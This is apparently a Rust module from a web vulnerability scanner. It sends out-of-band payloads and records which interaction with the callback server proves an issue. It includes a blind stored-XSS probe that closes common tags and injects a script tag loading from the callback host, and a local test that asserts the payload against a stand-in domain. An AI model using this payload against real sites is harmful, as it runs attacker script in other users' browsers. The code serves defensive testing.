//! One payload that makes the target call the Collaborator server, and the
//! issue its call proves.

use super::*;

/// What one payload is, apart from the name it is told to call.
pub(super) struct Callout<'a> {
    /// The Collaborator slot, as [`slots_for`] listed it.
    pub slot: &'a str,
    /// The interaction that proves it: "DNS", or "CNAME" for a lookup only
    /// the injected command makes.
    pub proof: &'static str,
    pub issue: &'static str,
    /// What the call shows and what to do about it.
    pub detail: &'a str,
}

/// Send `payload(host)` from insertion point `pt` and keep the issue for when
/// the Collaborator hears from `host`. Nothing is sent without an id.
pub(super) fn call_out(
    cx: &ScanCtx,
    st: &mut ScanState,
    pt: &mut PointRun,
    callout: Callout,
    payload: impl FnOnce(&str) -> String,
) {
    if cx.stopped() {
        return;
    }
    let (idx, ip) = (pt.idx, pt.ip);
    let Some((_, token, domain)) = oob_slot(&cx.oob, idx, &ip.name, callout.slot, &mut st.oob_used)
    else {
        return;
    };
    let shown = payload(domain);
    let new_req = inject_payload(&cx.req, ip, &shown);
    let resp = cx.send(new_req.as_bytes());
    let delivery = webprobe_collab::oob::delivery_sentence(
        "The payload",
        &shown,
        &ip.describe_short(true),
        ".",
    );
    let issue = mk(
        "high",
        callout.issue,
        &cx.entry,
        format!("{}{delivery}", callout.detail),
    )
    .with_evidence(vec![ScanEvidence::new(new_req.as_bytes(), resp.as_deref())]);
    cx.shared
        .oob
        .register(token.clone(), Some(callout.proof), issue);
    cx.progress();
}

/// Send a script tag that loads from the Collaborator, for a page someone else
/// is shown later (blind XSS). Only the fetch of the script proves it: reading
/// the name is not running it.
pub(super) fn probe_script(cx: &ScanCtx, st: &mut ScanState, pt: &mut PointRun) {
    let value = pt.ip.decoded_value();
    let callout = Callout {
        slot: SCRIPT_SLOT,
        proof: "HTTP",
        issue: "Cross-site scripting (stored)",
        detail: "Something that renders HTML loaded a script named in the value: the application stores it, or passes it on, and shows it without encoding, where the scan cannot see it. An attacker's script runs in the browser of whoever opens that page. Encode the value where it is written into HTML.",
    };
    call_out(cx, st, pt, callout, |host| {
        format!("{value}\"'></title></textarea></style></script><script src=//{host}/x></script>")
    });
}

/// The slot of the script that calls home.
pub(super) const SCRIPT_SLOT: &str = "xssb";

#[cfg(test)]
pub(super) mod lab {
    use crate::net::{HistEntry, Shared};
    use std::sync::Arc;

    /// Scan a POST of `body` with only the checks `checks`, ids in the slots of
    /// the first point whose name starts with `prefix`; the decoded requests
    /// that named the Collaborator, in order, and the slot of each id.
    pub(crate) fn scan(checks: &[&str], prefix: &str, body: &str) -> (Arc<Shared>, Vec<String>) {
        crate::test_checks();
        let seen = Arc::new(std::sync::Mutex::new(Vec::new()));
        let log = seen.clone();
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = super::super::tests::lab_serve(listener, move |_, _, raw| {
            log.lock().unwrap().push(raw.to_string());
            "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 5\r\nConnection: close\r\n\r\nsaved".into()
        });
        let shared = crate::net::Shared::in_memory();
        let mut cfg = crate::scan_config::ScanConfig::default();
        for (id, ..) in crate::scan::check_catalogue() {
            if !checks.contains(&id) {
                cfg.disabled_checks.insert(id.into());
            }
        }
        *crate::scan_config::shared_config(&shared).lock() = cfg;
        let mut e = HistEntry {
            method: "POST".into(),
            host: "127.0.0.1".into(),
            port,
            path: "/find".into(),
            ..Default::default()
        };
        e.req_raw = format!(
            "POST /find HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {}\r\n\r\n{body}",
            body.len()
        )
        .into_bytes()
        .into();
        let oob: Vec<_> = (crate::scan::oob_slots(&shared, &e.req_raw).into_iter())
            .filter(|slot| slot.starts_with(&format!("#0:{prefix}")))
            .enumerate()
            .map(|(n, slot)| (slot, format!("tok{n}"), format!("tok{n}.oast.test")))
            .collect();
        crate::scan::start_active_scan(shared.clone(), e, &oob, &[]);
        shared.scan.wait_idle(None);
        let sent = (seen.lock().unwrap().iter())
            .filter(|raw| raw.contains("oast.test"))
            .map(|raw| webprobe_support::util::url_decode(&raw.replace('+', " ")))
            .collect();
        (shared, sent)
    }
}

#[cfg(test)]
mod tests {
    use super::lab;

    #[test]
    fn a_script_tag_is_proved_only_by_fetching_the_script() {
        let checks = ["active.xss-reflected", "active.xss-stored"];
        let (shared, sent) = lab::scan(&checks, "xssb", "q=a");
        assert_eq!(sent.len(), 1, "{sent:?}");
        assert!(
            sent[0].contains("</script><script src=//tok0.oast.test/x></script>"),
            "{}",
            sent[0]
        );
        // Something that only looks the name up has run nothing.
        let lookup = super::super::named_vuln_tests::lookup("tok0");
        assert!(shared.oob.match_interactions(&[lookup]).is_empty());
        let mut fetch = super::super::named_vuln_tests::lookup("tok0");
        fetch.detail = webprobe_collab::collaborator::InteractionDetail::Http(Default::default());
        let found = shared.oob.match_interactions(&[fetch]);
        assert_eq!(found[0].name, "Cross-site scripting (stored)");
    }
}
